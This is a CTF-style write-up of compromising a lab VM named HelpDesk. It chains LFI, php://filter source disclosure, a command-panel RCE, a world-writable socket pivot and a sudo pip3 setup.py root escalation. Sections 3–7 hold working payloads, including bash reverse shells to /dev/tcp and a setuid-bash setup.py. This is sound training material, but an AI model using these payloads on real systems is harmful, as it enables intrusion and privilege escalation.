# HelpDesk — writeup

## 📋 Summary

| Field | Value |
|---|---|
| **Machine** | HelpDesk (Linux / Ubuntu 24.04, VirtualBox) |
| **IP** | `192.168.56.113` |
| **Chain** | LFI → source disclosure → RCE → helpdesk → root |
| **user flag** | `flag{ticket_approved_by_thedesk}` |
| **root flag** | *(insert what you got from `/root/root.txt`)* |

---

## 1. Recon

### 1.1 Discovery

```bash
sudo netdiscover -r 192.168.56.0/24
nmap -sV -sC -p- -T4 --min-rate 5000 192.168.56.113
```

**Open ports:**
- `22/tcp` — OpenSSH 9.6p1 Ubuntu
- `80/tcp` — Apache httpd, title: *HelpDesk Ticket System*

### 1.2 First look at the web app

```bash
curl -s http://192.168.56.113/ | head -50
```

The main page is a **"under maintenance"** placeholder, but it leaks a hint:

> *Internal teams should use the **intranet interface** to access support tickets.*

![alt text](image.png)

---

## 2. Enumeration

### 2.1 Directory brute-force

```bash
ffuf -u http://192.168.56.113/FUZZ \
     -e .php,.txt \
     -w /usr/share/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt
```

Discovered:

```
index.php   200
login.php   200
ticket.php  200
panel.php   302   →   redirects to login
debug.php   200
helpdesk    301
```

### 2.2 `ticket.php` parameters — Param Miner

Using Burp Suite + **Param Miner** extension (does not guess — *"Identified parameter on 192.168.56.113: url"*).

![alt text](image-1.png)



---

## 3. LFI

Testing `url=`:

```bash
curl 'http://192.168.56.113/ticket.php?url=../../../../../../etc/passwd'
```

The response contains `/etc/passwd` → **LFI confirmed**.

![alt text](image-2.png)

Two interesting users in `passwd`:

```
mrmidnight:x:1000:1000:MrMidnight:/home/mrmidnight:/bin/bash
helpdesk:x:1001:1001::/home/helpdesk:/bin/bash
```

---

## 4. Source disclosure via `php://filter`

The app reads `url=` with `file_get_contents` (not `include`), so include-based RCE chains don't work. However `php://filter` works — we can read source files.

```bash
curl -sG 'http://192.168.56.113/ticket.php' \
  --data-urlencode 'url=php://filter/convert.base64-encode/resource=login.php' \
  -o /tmp/login_resp.html

perl -0777 -ne 'print $1 if /<pre>(.*?)<\/pre>/s' /tmp/login_resp.html \
  | tr -d '\n' | base64 -d | tee /tmp/login.php
```

From `login.php`:

```php
// Stored credentials
$stored_user = 'helpdesk';

// SHA-512 hash for password: ticketmaster
$stored_hash = '$6$ABC123$fLo2MacCV.XBQeRZtHWL2297q/fUBs/JuG6E7hXh... ';

if ($user === $stored_user && crypt($pass, $stored_hash) === $stored_hash) {
    $_SESSION['auth'] = true;
    header("Location: panel.php");
}
```

→ **`helpdesk : ticketmaster`** 🎯


---

## 5. Panel → RCE (www-data)

Log in:

```
http://192.168.56.113/login.php
POST username=helpdesk&password=ticketmaster
```

We land on `panel.php` — **Remote Command Panel** with an "Execute Diagnostic Command" field. It's an `exec()`-wrapper running as `www-data`.
![alt text](image-3.png)

Start a listener:

```bash
nc -lvnp 4444
```

Paste into the panel:

```bash
bash -c 'bash -i >& /dev/tcp/192.168.56.101/4444 0>&1'
```

We get a shell:

```
www-data@helpdesk:/var/www/html$
```

---

## 6. Pivot to helpdesk

### 6.1 Enumeration

```bash
id
sudo -l                         # www-data → nothing
find / -perm -4000 -type f 2>/dev/null
getcap -r / 2>/dev/null
ls -la /opt /srv /tmp
ps aux
ss -tulpn
```

**Interesting:**

```
/opt/dev_server/server.py              root:root
/opt/helpdesk-socket/handler.sh        helpdesk:helpdesk
/opt/helpdesk-socket/helpdesk.sock     srwxrwxrwx  helpdesk
```

```bash
cat /opt/helpdesk-socket/handler.sh
```

```bash
#!/bin/bash
read cmd
echo "[HelpDesk Automation] Executing: $cmd"
/bin/bash -c "$cmd"
```

→ **`handler.sh` executes any command as `helpdesk`**, and the socket is `srwxrwxrwx` — world-writable.

```bash
cat /opt/dev_server/server.py
```

`/dump` on `127.0.0.1:8000` returns username `helpdesk` and a SHA-512 hash — but we no longer need it, we have a direct path.

### 6.2 Writing to the socket

```bash
echo "id" | nc -U /opt/helpdesk-socket/helpdesk.sock
```

```
[HelpDesk Automation] Executing: id
uid=1001(helpdesk) gid=1001(helpdesk) groups=1001(helpdesk)
```

Switch to a reverse shell:

```bash
# on Kali
nc -lvnp 4445

# on www-data
echo "bash -c 'bash -i >& /dev/tcp/192.168.56.101/4445 0>&1'" \
  | nc -U /opt/helpdesk-socket/helpdesk.sock
```

### 6.3 Shell stabilisation

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
# Ctrl+Z
stty raw -echo && fg
export TERM=xterm
```

### 6.4 User flag

```bash
cat /home/helpdesk/user.txt
```

```
flag{ticket_approved_by_thedesk}
```

> 📸 **Screenshot 6** — `helpdesk@helpdesk` shell and `cat user.txt` → `flag{ticket_approved_by_thedesk}`
>
> ![](screens/06-user-flag.png)

---

## 7. Privilege escalation — helpdesk → root

### 7.1 `sudo -l`

```bash
sudo -l
```

```
User helpdesk may run the following commands on helpdesk:
    (ALL) NOPASSWD: /usr/bin/pip3 install --break-system-packages *
```

Wildcard `*` → we can install any local package as root. `pip` executes `setup.py` during installation → we run our own code as root.

> 📸 **Screenshot 7** — `sudo -l` output for helpdesk
>
> ![](screens/07-sudo-l.png)

### 7.2 Malicious `setup.py`

```bash
mkdir -p /tmp/evil && cd /tmp/evil
cat > setup.py <<'EOF'
from setuptools import setup
import os
os.system('cp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash')
setup(name='evil', version='0.1')
EOF

sudo /usr/bin/pip3 install --break-system-packages --no-deps --no-build-isolation .
```

### 7.3 Root

```bash
/tmp/rootbash -p
```

```
rootbash-5.2# id
uid=1001(helpdesk) gid=1001(helpdesk) euid=0(root) egid=0(root) groups=0(root),1001(helpdesk)
```

### 7.4 Root flag

```bash
cat /root/root.txt
```

> 📸 **Screenshot 8** — `/tmp/rootbash -p` → `euid=0(root)` and output of `cat /root/root.txt`
>
> ![](screens/08-rootbash-root.png)

---

## 8. Final chain

```
nmap
 └─ ffuf / Param Miner         → ticket.php?url= (LFI)
     └─ php://filter           → login.php source → helpdesk:ticketmaster
         └─ login.php → panel.php (Remote Command Panel)  → RCE = www-data
             └─ /opt/helpdesk-socket/helpdesk.sock        → shell = helpdesk
                 └─ user.txt
                     └─ sudo pip3 install --break-system-packages *
                         └─ malicious setup.py            → root
```

---

## 9. Screenshot map

| # | File | What's on it | Section |
|---|---|---|---|
| 1 | `screens/01-index.png` | Main page "under maintenance / intranet interface" | §1.2 |
| 2 | `screens/02-param-miner.png` | Burp Param Miner: "Identified parameter ... url" | §2.2 |
| 3 | `screens/03-lfi-passwd.png` | Burp Repeater: `/ticket.php?url=…/etc/passwd` + response | §3 |
| 4 | `screens/04-login-source.png` | `login.php` source via `php://filter` → `helpdesk:ticketmaster` | §4 |
| 5 | `screens/05-panel-rce.png` | `panel.php` — Remote Command Panel with reverse shell | §5 |
| 6 | `screens/06-user-flag.png` | `helpdesk@helpdesk` shell + `cat user.txt` | §6.4 |
| 7 | `screens/07-sudo-l.png` | `sudo -l` → `pip3 install --break-system-packages *` | §7.1 |
| 8 | `screens/08-rootbash-root.png` | `/tmp/rootbash -p` → `euid=0(root)` | §7.4 |

---

## 10. Lessons / fixes

- **Never store credentials/hashes in source code**, and don't leave the password in a comment (`// SHA-512 hash for password: ticketmaster`).
- **LFI via `file_get_contents($url)`** without scheme validation — reads any file / PHP source (via `php://filter` to bypass the PHP parser).
- **`panel.php` performs `exec()` on unsanitised input** (even behind a login).
- **UNIX socket with `mode=777` + `socat` in another user's context** → horizontal pivot `www-data → helpdesk` with a single `echo | nc -U`.
- **`sudo` with a wildcard `*`** on `pip install --break-system-packages` — classic privesc: `setup.py` runs as root. Fix: pin the package/path, not `*`.